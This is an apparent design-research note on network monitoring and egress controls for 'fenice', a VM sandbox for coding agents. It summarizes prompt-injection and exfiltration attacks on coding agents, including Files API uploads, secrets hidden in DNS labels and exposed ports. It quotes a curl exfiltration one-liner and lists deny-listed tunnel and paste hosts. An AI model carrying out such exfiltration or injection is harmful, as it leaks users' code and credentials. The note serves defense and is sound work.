# Traffic inspection: what similar systems do, and the features fenice should take

Date: 2026-12-17. Read-only research. No code changed.

## Question

What do similar systems do to inspect, limit and watch the network traffic
of the code they run, and why? Which of those features would make fenice
better, from the Host side, with no guest agent and (for now) no eBPF?

Three passes, then checked by hand against the repository:

1. The code in `_vendor`: Cilium and Hubble, Tetragon, Falco (and its rules
   repository), Tracee, E2B infra, gVisor, Kata, Firecracker, Cloud
   Hypervisor.
2. Agent sandbox products on the web: Claude Code sandboxing and cloud
   sessions, Codex internet access, the GitHub Copilot agent firewall,
   StepSecurity Harden-Runner, Docker Sandboxes, E2B, Modal, Vercel Sandbox,
   Cloudflare, Fly.io Sprites, microsandbox. Plus the published attacks on
   coding agents.
3. General network monitors on the web: Zeek, Suricata, ntopng and nDPI,
   Arkime, RITA, Little Snitch and OpenSnitch, NextDNS, pfSense, AWS
   GuardDuty and VPC Flow Logs.

This note leaves out what is already planned:

- the egress allowlist by name and address, and its count mode (#119,
  #120, #121, `egress-allowlist.md`);
- the TLS-intercepting proxy, with `Host` equal to the SNI and a method and
  path policy on credential hosts (#112, #113, `tls-interception-proxy.md`
  sections 5.3 and 6.8);
- `fenice kill` (#122), `fenice log` (#123), rate limiters (#288), the
  lifetime limit (#179), the refusal of UDP 443 and TCP 853 (#114), cutting
  connections when the list shrinks (#178), and `vm pcap`
  (`similar-projects.md` idea 9).

Where another system adds a useful detail to one of these, the note says so
in section 6.

## How each claim is known

- **[code]**: read in the `_vendor` source at the cited file and line.
- **[docs]**: read in the project's own docs or rule files.
- **[web]**: read on the cited web page during this research.
- **[search]**: seen only in a search summary or a third-party page.
- **[inferred]**: my own design or reasoning.

Every "how fenice could do it" part is [inferred]. I checked these claims
again by hand:

- The kernel option list, in `docs/research/router-vm.md` section 3.3.
- Firecracker's `tx_spoofed_mac_count`, at `devices/virtio/net/device.rs:573`.
- Anthropic's block of another organization's API key (cloud-environments
  page, "Starting the week of December 14, 2026").
- The GitHub proxy rules, on the same page.
- The arXiv paper on agent traffic and beacon scores (2609.19091).

## Result

The big lesson comes from the published attacks. The hard exfiltration
cases go through hosts that must stay allowed: GitHub, the package
registries and the model API. Three examples:

- **Claude "Pirate" (2025).** A prompt injection made Claude upload private
  files to `api.anthropic.com`, the Files API, with the attacker's own API
  key [search].
- **tj-actions (2025).** The payload came from `gist.githubusercontent.com`
  [web].
- **Shai-Hulud (2025).** This npm worm put the stolen secrets in a public
  GitHub repository under the victim's own account [search].

So a name allowlist stops the easy cases, but the strong features control
**what a request to an allowed host may do**, and **notice** what the VM
does.

The second lesson comes from what fenice has. fenice already holds all the
data a good monitor needs:

- every connection, in conntrack in the root namespace (ADR 0013);
- every DNS answer, which the resolver sends to `feniced`;
- a place to warn, at the top of every CLI command.

What is missing is the layer that turns this data into records, numbers and
alerts.

My ranked list. Effort: S = days, M = one to three weeks.

| # | Feature | Needs | Effort |
|---|---|---|---|
| 1 | Tripwires: alert on events an honest guest never causes, optional auto-kill | counters on rules that exist | S |
| 2 | A reason on every refusal | #134 ruleset | S |
| 3 | Flow records with bytes, duration and the DNS name | `nf_conntrack_acct`, and maybe 2 kernel options | M |
| 4 | Per-VM summary table: destination, verdict, counts, first and last seen | 3 | S to M |
| 5 | Alerts with dedup, acknowledge and mute | alert store | S |
| 6 | Upload counters per destination, and a daily byte budget | 3, Firecracker rate limiter | S to M |
| 7 | First-seen destination alerts after a learning time; `egress suggest` from count mode | 4, 5 | S |
| 8 | Ask the owner about a refused name: `fenice pending`, `fenice allow --for 1h` | 2 | S, M with held answers |
| 9 | A built-in deny list for every VM: request catchers, tunnels, paste sites, mining pools, public DoH, IP echo | dnsmasq | S |
| 10 | Scan and fan-out limits: new connections per second, distinct destinations per minute | nftables `limit`, `dynset` | S |
| 11 | DNS tunnel scoring for listed zones; refuse TXT and NULL for allowlist VMs | DNS log | S to M |
| 12 | A middle mode: any public address, only ports 22, 80, 443 and 9418 | nftables | S |
| 13 | First-bytes reader: SNI, ALPN, JA4, protocol per port, Stratum | NFLOG with snaplen | M |
| 14 | Packet ring per VM, frozen on a tripwire or `fenice kill` | `AF_PACKET` | M |
| 15 | Proxy: only the owner's identity may leave on a credential host | #112 | S after #112 |
| 16 | Proxy: GitHub rules: the VM's repos only, branch pushes only, no GraphQL | #112 | M |
| 17 | Proxy: read-only mode per host (GET, HEAD, OPTIONS) | #112 | S after #112 |
| 18 | Proxy: alert on a placeholder sent to the wrong host; exact-match scan for the real secrets | #112 | S after #112 |
| 19 | Held pushes: the proxy pushes to a bare repo on the Host until the owner approves | 16 | M |
| 20 | Network profiles with a "lethal trifecta" warning; setup and work phases | Spec | S to M |

Items 1, 2, 4 and 5 shape code that is being written now (#134, #123), so
they are the cheapest to do first. Items 15 to 19 are the strongest
defenses against agent exfiltration, but they all wait for the TLS proxy.

Things I would not do are in section 5.

## 1. Seeing what a VM does

### 1.1 Flow records with bytes, duration and the DNS name

**What.** One record per connection when it ends: the start time, the
duration, the 5-tuple, bytes and packets each way, how it ended, and the
name the VM looked up for that address:

```
2026-12-17T10:04:11Z fowl tcp 10.122.3.2:51544 -> 140.82.121.4:443
  name=github.com dur=38.2s up=4.1KiB down=2.3MiB end=closed
2026-12-17T10:04:15Z fowl tcp 10.122.3.2:51560 -> 45.9.20.1:4444
  name=- dur=21.0s up=0 down=0 end=no-reply
```

`name=-` means the VM never resolved that address. That is a hard-coded IP,
DNS over HTTPS, or an address learned another way. nDPI flags the same case
as `NDPI_UNRESOLVED_HOSTNAME` [web].

**Why others have it.**
- Zeek's conn.log and Suricata's flow events are each tool's base log.
  Almost every detection is a query over them [web].
- Tracee has `net_flow_tcp_begin` and `net_flow_tcp_end` for "incident
  response" [docs]. It keeps a DNS cache to fill a `dst_dns` field on each
  flow (`aquasecurity-tracee/pkg/datastores/dns/dnscache.go:26-80`) [code].
- AWS VPC Flow Logs give the same record per network interface [web].

**How in fenice.**
- Turn on the sysctl `net.netfilter.nf_conntrack_acct=1`. It is off by
  default, and it fills the byte and packet counters each way [web, kernel
  docs].
- Then choose one of two ways:
  1. **Exact.** Add `CONFIG_NF_CONNTRACK_EVENTS` and
     `CONFIG_NF_CONNTRACK_TIMESTAMP`. Both are off today
     (`router-vm.md` section 3.3). `feniced` listens to the ctnetlink
     destroy group in reliable event mode, so no record is lost. These are
     new kernel code in the packet path, so they need an ADR 0011 entry.
  2. **No new kernel option.** `feniced` dumps the VM's entries by ct mark
     (ADR 0014) every few seconds. It writes a record when an entry is gone.
     It misses connections shorter than the poll and the last seconds of
     bytes. The planned NFLOG "new connection" line still catches every
     start.
- The name comes from the resolver. It already sends every answer to
  `feniced` for allowlist VMs (ADR 0013). For `egress: internet` VMs, it
  would send the same message as "observe only", with no set write. Key the
  address -> name map per VM: one VM's answers must never name another VM's
  flows.

This is the base for items 4, 6, 7, 10 and 13.

### 1.2 A per-VM summary table

**What.** One row per (destination, port, name, verdict, reason), with
`first_seen`, `last_seen`, a connection count and bytes each way. For
example, `fenice log fowl --summary`:

```
NAME                 ADDRESS        PORT  VERDICT  CONNS  UP      DOWN    LAST
github.com           140.82.121.4   443   allow    212    1.2MiB  88MiB   2m ago
registry.npmjs.org   104.16.3.35    443   allow    1840   3.0MiB  410MiB  1h ago
evil.example         -              443   refused  9      -       -       3d ago
```

**Why.** E2B stores this table (`sandbox_egress`) in ClickHouse
(`e2b-dev-infra/packages/clickhouse/migrations/20260818120000_add_sandbox_egress.sql`)
[code]. A later migration raised its retention from 7 to 30 days
(`20260929120000_extend_sandbox_egress_ttl.sql`) [code]. That suggests
people used it for investigations. Little Snitch's Network Monitor and
ntopng's top-talkers view answer the same question: "what did this VM talk
to?" [web].

**How.** `feniced` builds the rows from the NFLOG lines and the flow
records. It flushes them to SQLite every minute. This table is also the
input of the planned count mode and of item 7's `egress suggest`. The
nftables `last` expression is built in. On each allowlist set element, it
shows entries that were never used and can be removed [inferred].

**Storage that a noisy VM cannot fill.** Hubble's file export has a size
cap, a backup count and a field mask
(`cilium-cilium/Documentation/observability/hubble/configuration/export.rst:70-85`)
[docs]. fenice should cap rows per VM per hour, and when the cap is hit
write one row "and N more". Then a hostile VM cannot push out the evidence
of another VM [inferred].

### 1.3 A reason on every refusal

**What.** Every refused packet is counted and logged with its reason:
`not-listed`, `private-destination`, `metadata-address`, `udp-443`,
`dot-853`, `conn-cap`, `new-rate`, `spoofed-source`, `vm-namespace-input`.

**Why.**
- Cilium numbers each drop reason, for example 133 "Policy denied" and 132
  "Invalid source ip" (`cilium-cilium/pkg/monitor/api/drop.go:36-84`)
  [code]. It exports `drop_total{reason}` [docs].
- E2B records `decision` and `match_type`, and separate errors such as
  `resolved_ip_blocked` and `limit_exceeded`
  (`e2b-dev-infra/packages/orchestrator/pkg/tcpfirewall/metrics.go:26-53`)
  [code].
- Without a reason, the owner cannot tell "my list is missing a name" from
  "the guest is doing something hostile" [inferred].

**How.** A named counter per reason per VM, and one NFLOG group or prefix
per reason, so `feniced` does not parse rule text. It is cheap to add while
#134 writes the ruleset.

### 1.4 Per-VM network numbers

For each VM: bytes up and down, new connections per minute, refusals by
reason, DNS answers by rcode, and SYNs that got no reply. Also Firecracker's
own counters (`devices/virtio/net/metrics.rs:118-168`) [code]:
- `tx_rate_limiter_throttled` tells the owner that the rate limiter is what
  makes the VM slow;
- `tx_spoofed_mac_count` feeds item 2.1.

All of these come from counters that already exist. Hubble exports the same
set (`metrics.rst:1325-1530`) [docs].

## 2. Signals that a VM is doing something bad

### 2.1 Tripwires, with optional auto-kill

**What.** Some refusals never happen with an honest guest. The first one
raises an alert in `fenice list` and on the health line. A per-VM option
runs `fenice kill` at once. The list:

- a source address that is not the guest's (the anti-spoof rule);
- a frame with a MAC that is not the guest's. Firecracker counts this but
  does not drop it (`devices/virtio/net/device.rs:569-573`) [code];
- DNS to any resolver but the gateway;
- a packet to a cloud metadata address (`169.254.169.254`,
  `168.63.129.16`), the Host, the LAN or another private range;
- a public name whose answer is a private address (DNS rebinding;
  GuardDuty `UnauthorizedAccess:EC2/MetadataDNSRebind` [web]).

**Why.** Tetragon's example policy says to force approved DNS servers "and
to treat transgressions as evidence of malicious activity, resulting in the
process being killed"
(`cilium-tetragon/examples/tracingpolicy/dns-only-specified-servers.yaml:1-22`)
[docs]. The rules already exist or are planned. Only the counter and the
reaction are new.

**Proof (ADR 0011).** For each tripwire: a guest that does the thing makes
the alert appear, and with auto-kill on, the VM ends up paused with its
network cut.

### 2.2 Upload counters and a daily byte budget

**What.** Bytes up per destination per hour. Alert when one destination
gets more than N MiB up, or a high up/down ratio, unless it is a known
upload host (`github.com` for push, the model API). An optional daily
budget per VM: past it, `feniced` slows the VM, or cuts it.

**Why.**
- A coding VM mostly downloads. A big upload to a new host is the clearest
  network sign of exfiltration [inferred].
- GuardDuty has `Behavior:EC2/TrafficVolumeUnusual` [web], and nDPI has
  `NDPI_UNIDIRECTIONAL_TRAFFIC` [web].
- THREAT_MODEL "The bill": outgoing traffic costs money in the cloud.

**How.** Per-direction counters from item 1.1. No `NFT_QUOTA` is needed
(it is not built in): `feniced` reads the numbers and acts on them. It can
slow a running VM with Firecracker's `PATCH /network-interfaces/{id}`, with
no restart.

### 2.3 Scan and fan-out limits

**What.** A limit on **new** connections per second per VM, and a count of
distinct destinations per minute. Alert past a threshold.

**Why.** THREAT_MODEL "Abuse reports": one VM that scans can get the Host's
address blocked. The `ct count` cap limits open connections, but a scanner
opens and drops them fast and stays under it [inferred]. GuardDuty has
`Recon:EC2/Portscan` [web]. Hubble exports `tcp_flags_total` and
`port_distribution_total` for this [docs].

**How.** Built-in expressions only:

```
set fanout_3 { type ipv4_addr . inet_service; flags timeout; timeout 60s; size 4096; }
...
ct state new add @fanout_3 { ip daddr . th dport } counter name "fanout_3"
ct state new limit rate over 50/second burst 200 packets counter name "newrate_3" drop
```

`feniced` reads the set's size every few seconds.

### 2.4 DNS tunnels through listed zones

**What.** Per VM and per registered domain, count: distinct subdomains,
the longest label, random-looking labels (hex, base32, high entropy), TXT
and NULL queries, and the NXDOMAIN rate. Alert past a threshold, for
example 200 distinct names under one domain in 10 minutes, or a label over
52 characters (Elastic's threshold [web]).

**Why.** `egress-allowlist.md` section 3 says a tunnel through subdomains
of a **listed** name is not stopped, because dnsmasq forwards it. So
detection is the only control left. The same data in a label also carried
CVE-2025-55284, where Claude Code ran `ping <secret>.attacker.com` [search].
RITA, GuardDuty `Trojan:EC2/DNSDataExfiltration` and nDPI all score these
signals [web].

**How.** A sliding window over the answers `feniced` already gets. For
allowlist VMs, also refuse TXT, NULL and ANY queries unless the Spec lists
them. A coding agent needs A records and almost never TXT [inferred].

### 2.5 A built-in deny list, even for `egress: internet`

**What.** A small list in the Host image. The resolver answers NXDOMAIN for
these names, and a lookup is an alert. Each category can be turned off in
the Spec:

- request catchers: `webhook.site`, `pipedream.net`, `requestbin.*`,
  `beeceptor.com`;
- out-of-band test hosts: `*.oast.*`, `interact.sh`;
- paste and file drops: `pastebin.com`, `paste.ee`, `transfer.sh`, `0x0.st`;
- reverse tunnels: `ngrok.io`, `ngrok-free.app`, `trycloudflare.com`,
  `loca.lt`, `serveo.net`;
- IP echo: `api.ipify.org`, `ifconfig.me`, `icanhazip.com`;
- mining pools: Falco's `miner_domains` list, about 70 names [docs];
- public DoH resolvers: `dns.google`, `cloudflare-dns.com`, NextDNS. These
  hide lookups from the DNS log and so defeat items 1.1, 2.4 and 3.1.

**Why.**
- Shai-Hulud sent secrets to `webhook.site` [search].
- Harden-Runner published a detection for traffic to `api.ipify.org` [web].
- The Devin attack chain made the agent expose a port to the internet
  [search]. A tunnel service does the same thing from inside.
- sandbox-runtime checks `deniedDomains` first, before any allow rule [web].
- Falco turned its own miner **port** rule off by default because of false
  positives [docs]. The lesson: match the **names** the VM looks up. fenice
  sees them for free.

The list itself is mine. No product publishes one [inferred].

### 2.6 First-seen destinations, after a learning time

**What.** Learn the names and addresses each VM normally reaches. After a
learning time, the first contact with a new one is one warning:

```
! fowl: first contact with pastebin.com (1.2 KiB up), 3 min ago
```

**Why.** Harden-Runner caught tj-actions this way: "an unexpected endpoint
appeared in the workflow's network traffic" [web]. The payload host
(`gist.githubusercontent.com`) would pass a rule that allows GitHub. The new
name was the signal. Little Snitch documents the same flow: silent-allow
mode records connections, you make rules, then alert mode makes alerts rare
[web]. Zeek's known-hosts does it too [web].

**How.** Built on the summary table (1.2). It fits `egress: internet` VMs
best. For allowlist VMs, a new name is already refused.

### 2.7 First bytes of each connection: SNI, JA4, protocol per port

**What.** Copy the first data packet of each guest connection to `feniced`,
and read at most 512 bytes:

- **TLS ClientHello:** log the SNI and ALPN, and compute a JA4 fingerprint.
  Compare the SNI with the names the VM resolved for that address.
  - SNI `evil.example` on an address the VM got for `github.com` means
    domain fronting or a shared CDN address.
  - No SNI at all is suspicious.
- **Protocol on a port:** non-TLS on 443, SSH (`SSH-2.0-`) on any port but
  22, Stratum JSON (`"mining.subscribe"`) anywhere.

**Why.**
- E2B reads the SNI on port 443 and the `Host` on port 80 for its egress
  decisions (`tcpfirewall/handlers.go:52-60`) [code]. It stores
  `server_name` in its egress table [code].
- Falco flags SSH on a non-standard port as a reverse-shell sign [docs].
- ET Open rules 2017872 and 2017873 match Stratum [search].
- Zeek's ssl.log, Suricata's tls events and nDPI's `TLS_MISSING_SNI` and
  `TLS_NOT_CARRYING_HTTPS` do this [web].
- JA4 is the best answer to "which kind of client was it" without a guest
  agent. A coding VM has a few TLS clients (curl, Node, Python, Go, git), so
  a new fingerprint is context for other alerts [inferred].

This gives domain-fronting visibility to every VM, with no CA and no proxy.

**How.** One rule with NFLOG and a small `snaplen` (`nft_log.c:125`)
[code]. Match the first packets with `ct original packets < 5`, which needs
`nf_conntrack_acct=1` (`nft_ct.c:126-143`) [code], plus a `limit`. The
packet still passes. Parse in pure Go. If a ClientHello spans two packets,
log "fragmented" and move on.

**License.** Only plain JA4 is BSD 3-Clause. JA4S, JA4H, JA4X and the rest
are under the FoxIO License, which needs an OEM license for a product that
is sold [web]. Use plain JA4 only.

### 2.8 A packet ring per VM, frozen on an alert

**What.** Detail for the planned `vm pcap`. Keep the last few MiB of
**headers only** per VM in memory. Write them to disk when a tripwire fires
or on `fenice kill`. Then the minute before the alert exists as evidence,
even if nobody ran `vm pcap`.

**Why.**
- Arkime keeps metadata for a long time and raw packets only for chosen
  windows [web].
- Tracee captures headers only by default, with snaplen choices and a
  warning on `max` (`aquasecurity-tracee/docs/docs/forensics.md:336-360`)
  [docs]. Headers only also keep tokens in plain HTTP out of the file
  [inferred].
- gVisor's pcap writer is about 50 lines
  (`pkg/tcpip/link/sniffer/pcap.go:26-60`) [code].

**How.** An `AF_PACKET` socket on the VM's veth in the root namespace
(`CONFIG_PACKET` is kept). A packet socket copies every packet, so maybe
only for VMs marked as untrusted. Store the files with mode 0600 and delete
them with the VM.

## 3. Policy features

### 3.1 Ask the owner, and allow for a limited time

**What.**

```
$ fenice pending
fowl wants api.newthing.dev (3 lookups, last 20 s ago)
$ fenice allow fowl api.newthing.dev --for 1h
```

Optionally, the resolver holds the DNS answer for a few seconds while the
owner decides.

**Why.**
- Claude Code's sandbox proxy "handles user confirmation for newly
  requested domains" [web].
- OpenSnitch gives "once, always, until restart" and timed rules [web].
- Cilium's DNS proxy already holds answers for a short time
  (`--tofqdns-proxy-response-max-delay`,
  `cilium-cilium/Documentation/cmdref/cilium-agent.md:440`) [docs].
- An agent hits unlisted names often. Without a queue, the owner digs
  through logs, then edits the Spec [inferred].

**Rules.** An agent client key must not be able to approve
(`agent-mcp-and-scoped-keys.md`). A prompt-injected agent on the Mac must
not approve its own request. Rate-limit the questions, so an attacker
cannot flood the owner until they click "yes".

### 3.2 `fenice egress suggest`

This turns count mode into a ready Spec block. Harden-Runner's
Recommendations tab "suggests a block policy from outbound calls" [web].
Docker's `sbx policy log` does the same [search].

```
$ fenice egress suggest fowl
# 14 names seen in 3 days
allow:
  - registry.npmjs.org     # 1840 connections
  - api.anthropic.com      # 812 connections
```

### 3.3 A middle mode: any address, few ports

`egress: internet-web`: any public address, but only TCP 22, 80, 443 and
9418, plus DNS on the gateway. Mining (3333, 4444, 14444) and most reverse
shells use other ports (Falco `miner_ports` [docs]). E2B also treats ports
other than 80 and 443 apart (`pool.go:87-93`) [code]. This mode gives much
of an allowlist's value with no list to keep up. In nftables it is one set
of ports per VM.

### 3.4 Smaller items

- **A cap on addresses per listed name.** `egress-allowlist.md` section 1.8
  says a listed name whose DNS an attacker controls can open any public
  address. Cilium caps the addresses kept per name
  (`Documentation/security/policy/layer3.rst:514-526`; its docs say 50 and
  its flag reference says 1000) [docs]. A cap of about 64 limits the damage
  [inferred].
- **Clear refusals.** For nftables, `reject with tcp reset`, not a silent
  drop. Fly answers DNS with REFUSED and "fails fast rather than hanging"
  [web]. sandbox-runtime has `deniedDomainReasons`, "a model-facing reason"
  [web]. Without one, an agent waits for a timeout, retries, and then often
  looks for a way around [inferred].
- **DSCP CS1 on VM traffic.** E2B sets the "scavenger" class on sandbox
  egress (`pool.go:97-103`) [code]. Then a home router with SQM puts an
  agent's big download behind the owner's video call. It is one rule:
  `ip dscp set cs1`.
- **The policy only changes from outside.** Fly: "a Sprite can't rewrite
  its own egress rules" [web]. fenice is like this today. If fenice ever
  reads hints from the repository (for example `.fenice/egress.yaml`), they
  must be a **request** that the owner approves. A proof: a file that asks
  for `allow: ["*"]` changes nothing.

## 4. Features that need the TLS proxy (#112)

These are the strongest defenses against agent exfiltration. They all wait
for #112.

**Note for v1.** The VM holds its own GitHub token and Claude login
(decisions 14 and 16). So in v1 the "Pirate" attack is open to any VM with
`egress: internet` or with `api.anthropic.com` on its list. Nothing on the
Host can see which key a TLS request carries. This is a reason to move #112
forward, at least for the model API.

### 4.1 Only the owner's identity leaves on a credential host

**What.** On every host where the proxy injects a credential (the model
API, GitHub, a registry's publish endpoint), the proxy removes any
`Authorization`, `x-api-key` or cookie header that is not the placeholder.
If the VM sent a real-looking credential that is not the owner's, the proxy
refuses the request and raises a high-severity alert.

**Why.**
- The Pirate attack. Its author's fix: "limit Claude's network
  communications to the user's own account only" [search].
- Anthropic's cloud sessions now do this. "Starting the week of December
  14, 2026, some Claude API calls your code makes with another
  organization's credential fail in Anthropic-hosted sessions" with
  "Access restricted by network policy" [web].
- With this rule, "push to the attacker's own repository with the
  attacker's PAT" fails on `api.github.com` too.

Add path rules on the model API: allow `POST /v1/messages` and the few
endpoints the agent uses, and refuse `/v1/files` unless the Spec turns it
on.

### 4.2 GitHub rules in the proxy

Claude Code's cloud GitHub proxy [web]:
- "rejects branch deletions and pushes of anything other than a branch,
  such as a tag";
- rejects GraphQL with a 403, because one endpoint cannot be checked by
  path;
- limits API calls and archives to the repositories attached to the
  session, "even a public one".

For fenice:
- git smart-HTTP fetch and push only for the VM's repositories;
- pushes only to branches that match a pattern;
- no tags and no deletes;
- no GraphQL;
- no `gist.github.com` and no `gist.githubusercontent.com` unless the Spec
  asks for them.

The ref names of a push are in the request body as a pkt-line list, which
is small to parse. This adds to `tls-interception-proxy.md` section 6.8. It
fits ADR 0001: the VMs must not be able to harm the repository.

### 4.3 Read-only hosts

Each allowed host gets a mode: `read` (GET, HEAD and OPTIONS with no body)
or `full`. Codex's own example of the threat is a hidden
`git show HEAD | curl -X POST --data-binary @- https://httpbin.org/post`
[web]. Its cookbook says to allow "only GET, HEAD, and OPTIONS ... for
download-only workflows" [web]. sandbox-runtime and Vercel have the same
[web]. Make `read` the default for package registries and docs sites. Data
can still leave in a long URL, so also alert on very long query strings.

```yaml
egress:
  allow:
    - name: registry.npmjs.org
      mode: read
    - name: api.anthropic.com
      mode: full
```

### 4.4 Placeholder canary and real-secret scan

- **Placeholder canary.** A placeholder sent to a host it is not bound to
  is an attempt to move a credential. Section 6.8 of the proxy note already
  makes sure the wrong host gets only the placeholder. The new part is to
  **alert** on it. microsandbox blocks and logs it [search].
- **Real-secret scan.** fenice knows the exact real secrets, because it
  injects them. They should never appear in VM traffic. An exact match in a
  request body or URL has almost no false positives. Docker's MCP gateway
  has `--block-secrets` on by default [search].

### 4.5 Held pushes ("safe outputs")

GitHub Agentic Workflows let the agent only **propose** writes. A separate
job applies them after a check [search]. For fenice, add a per-VM setting
`push: hold`. The proxy takes the push into a bare repository on the Host.
The owner reviews the diff from the Mac, then fenice forwards it. This is
the right default for VMs that read untrusted issues.

### 4.6 Profiles, the lethal trifecta, and phases

- **Profiles.** Every product ships presets: Claude's None, Limited and
  Full; Codex's None, Common dependencies and All; Copilot's recommended
  list [web]. Users pick the easiest option unless the safe one is just as
  easy.
- **Trifecta warning.** Simon Willison's "lethal trifecta" is private data,
  untrusted content and a way to send data out [web]. Meta's "Rule of Two"
  says the same [search]. When a VM has credentials **and** open egress
  **and** reads untrusted input, `feniced` prints a warning that names the
  trifecta. It is a Spec check, not a block.
- **Phases.** Codex, Docker and Vercel run setup with wide access, then
  lock it before the agent starts [web]. Vercel says it plainly: "Start
  with Internet access, get required data, lock access and start untrusted
  process" [web]. For fenice, a Spec field `phase: setup | work`. Moving to
  `work` tightens the list and uses #178 to cut open connections. Fly does
  the same: "existing connections to newly-blocked domains are dropped"
  [web].

## 5. Things I would not do

- **Beacon scoring (RITA style) as an alert.** A September 2026 paper found
  that agent (MCP) traffic gets "a consistent 0.0 behavioral beacon score"
  from RITA, and that IDS rules did not flag it either (arXiv 2609.19091)
  [web]. In a VM full of agents and package managers, this signal is noise
  both ways. At most, it could be an offline report.
- **A full IDS (Suricata with ET Open) on the Host.** It costs CPU per
  packet, most rules are about Windows malware, and the same paper shows it
  misses agent patterns. Take the few useful checks (Stratum, mining names)
  as Go code instead.
- **Full packet capture of all traffic.** It costs disk and puts secrets on
  disk. On demand plus the frozen ring (2.8) is enough.
- **An IPFIX or NetFlow exporter.** It is only useful with an outside
  collector. `fenice log` with JSON lines does the job.
- **GeoIP blocking.** Coding VMs reach CDNs, so a country says little. A
  country or ASN column in the summary is fine.
- **RDAP lookups for newly registered domains.** They send the VM's lookups
  to the registries. Punycode (`xn--`) and look-alike checks against a
  short list (`github.com`, `pypi.org`, `registry.npmjs.org`) need no
  network, so they are fine.
- **Sending a VM's traffic through a chosen upstream proxy or VPN** (E2B's
  "bring your own proxy", `shared/pkg/sandbox-network/byop.go`). It is
  real, but large work. List it for later.

**Needs a guest agent or eBPF, so it is left out:** which **process** made
a connection. Falco, Tracee and Tetragon build their reverse-shell and
"network tool during npm install" rules on this. Copilot even shows the
command that made a blocked request [web]. fenice cannot. The docs should
say so plainly. JA4 (2.7) is the closest substitute.

## 6. Details for work already planned

- **#121 and #119.** Check private ranges against the **resolved
  addresses of allowed names**, and include the Host's own addresses.
  Codex: "allowing a domain does not by itself approve its private
  addresses" [web].
- **#123 `fenice log`:** live follow (`-f`), per-VM caps and rotation
  (1.2), and the reason field (1.3).
- **#178.** Use the same cut for a phase change (4.6) and for an expiring
  `allow --for` entry (3.1).
- **#112.** Use a per-VM CA whose key never leaves the proxy. Cloudflare and
  Vercel both use "a unique, per-sandbox CA" [web]. Intercept at the network
  layer, not through `HTTPS_PROXY`: Node `fetch`, the JVM and database
  drivers ignore it [web].
- **#112 and #121.** Choose one rule and test it: does binding a secret to
  a host also allow that host? Docker refuses a credential for a domain
  that its policy does not allow [search]. I suggest: no, the binding does
  not allow the host [inferred].
- **`vm pcap`:** headers only by default, and the frozen ring (2.8).
- **A router VM later (`router-vm.md`):** it keeps ADR 0013 for milestone
  2. If the router VM comes, the rules and readers of sections 1 to 3 move
  into it, and only their output goes to `feniced` over vsock. So keep the
  detectors in a package that does not care where the counters, NFLOG
  lines and DNS answers come from.
- **Correction for one web pass:** it assumed dnsmasq might forward names
  that are not listed. `egress-allowlist.md` section 6.2 already answers
  those locally and never forwards them. Only subdomains of listed names
  leave (2.4).

## Suggested order

1. Now, inside #134 and the M02 work: 1.3 reasons, 2.1 tripwires, 2.3 scan
   limits, 3.3 the port mode, and the DSCP rule.
2. With #123: 1.1 flow records (poll first, then decide on the two kernel
   options in an ADR 0011 entry), 1.2 the summary table, and an alert store
   with dedup, acknowledge and mute.
   - The alert store is from Zeek's notice framework: a type, an
     identifier, a suppression interval and a policy per type [web].
   - It matters because fenice prints warnings at the top of every command.
     Without dedup, the owner stops reading them after one noisy day.
3. Then the cheap detectors on that data: 2.2 uploads, 2.4 DNS tunnels, 2.5
   the deny list, 2.6 first-seen, 3.1 and 3.2.
4. Then 2.7 the first-bytes reader and 2.8 the ring.
5. With #112: 4.1 first (it is small and closes the Pirate case), then 4.2,
   4.3, 4.4, 4.5 and 4.6.

## Could not verify

- The Firewalla docs did not load. Nothing above depends on them.
- NextDNS feature details come from third-party pages only.
- I did not check the license of the Go JA4 library `exaring/ja4plus`.
- Cilium's default address cap per name: its docs say 50 and its flag
  reference says 1000.
- The Pirate, Shai-Hulud, CamoLeak and Devin attack details come from
  security write-ups that I saw through search, not from the vendors.
- All thresholds above (200 names in 10 minutes, 50 new connections per
  second, 64 addresses per name) are starting points, not measured.

## Sources

Vendor code, under `_vendor/` (file and line numbers are in the text):
Cilium, Tetragon, Tracee, Falco (rules from github.com/falcosecurity/rules,
main, 2026-12-17), E2B infra, Firecracker, gVisor.

Web:

- Claude Code cloud environments: https://code.claude.com/docs/en/cloud-environments.md
- Claude Code secure deployment: https://code.claude.com/docs/en/agent-sdk/secure-deployment.md
- Claude Code sandboxing: https://www.anthropic.com/engineering/claude-code-sandboxing
- sandbox-runtime: https://github.com/anthropic-experimental/sandbox-runtime
- Codex internet access: https://learn.chatgpt.com/docs/cloud/internet-access
- Codex security cookbook: https://learn.chatgpt.com/docs/enterprise/security-cookbook
- Copilot agent firewall: https://docs.github.com/en/copilot/how-tos/use-copilot-agents/coding-agent/customize-the-agent-firewall
- Harden-Runner and tj-actions: https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised , https://docs.stepsecurity.io/harden-runner
- Vercel Sandbox firewall: https://vercel.com/docs/sandbox/concepts/firewall
- Fly.io Sprites networking: https://docs.fly.io/sprites/concepts/networking
- Cloudflare sandbox auth: https://blog.cloudflare.com/sandbox-auth/
- microsandbox secrets: https://docs.microsandbox.dev/sandboxes/secrets
- Docker MCP gateway: https://docs.docker.com/reference/cli/docker/mcp/gateway/run/
- Claude Pirate: https://embracethered.com/blog/posts/2025/claude-abusing-network-access-and-anthropic-api-for-data-exfiltration/
- DNS exfiltration in Claude Code: https://embracethered.com/blog/posts/2025/claude-code-exfiltration-via-dns-requests/
- Devin ports: https://embracethered.com/blog/posts/2025/devin-ai-kill-chain-exposing-ports/
- Lethal trifecta: https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- Zeek conn.log and notice framework: https://docs.zeek.org/en/master/logs/conn.html , https://docs.zeek.org/en/master/frameworks/notice.html
- Suricata EVE: https://docs.suricata.io/en/latest/output/eve/eve-json-format.html
- nDPI flow risks: https://www.ntop.org/guides/nDPI/flow_risks.html
- GuardDuty EC2 findings: https://docs.aws.amazon.com/guardduty/latest/ug/guardduty_finding-types-ec2.html
- JA4: https://github.com/FoxIO-LLC/ja4
- RITA: https://github.com/activecm/rita
- Agents and beacons: https://arxiv.org/abs/2609.19091
- Arkime: https://arkime.com/
- Little Snitch modes: https://help.obdev.at/littlesnitch6/concepts-opmodes
- OpenSnitch: https://github.com/evilsocket/opensnitch/wiki/Configurations
- Conntrack sysctls: https://docs.kernel.org/networking/nf_conntrack-sysctl.html
- DNS tunnels: https://www.elastic.co/blog/plight-end-tunnel
- ET coinminer rules: https://rules.emergingthreats.net/open/suricata/rules/emerging-coinminer.rules
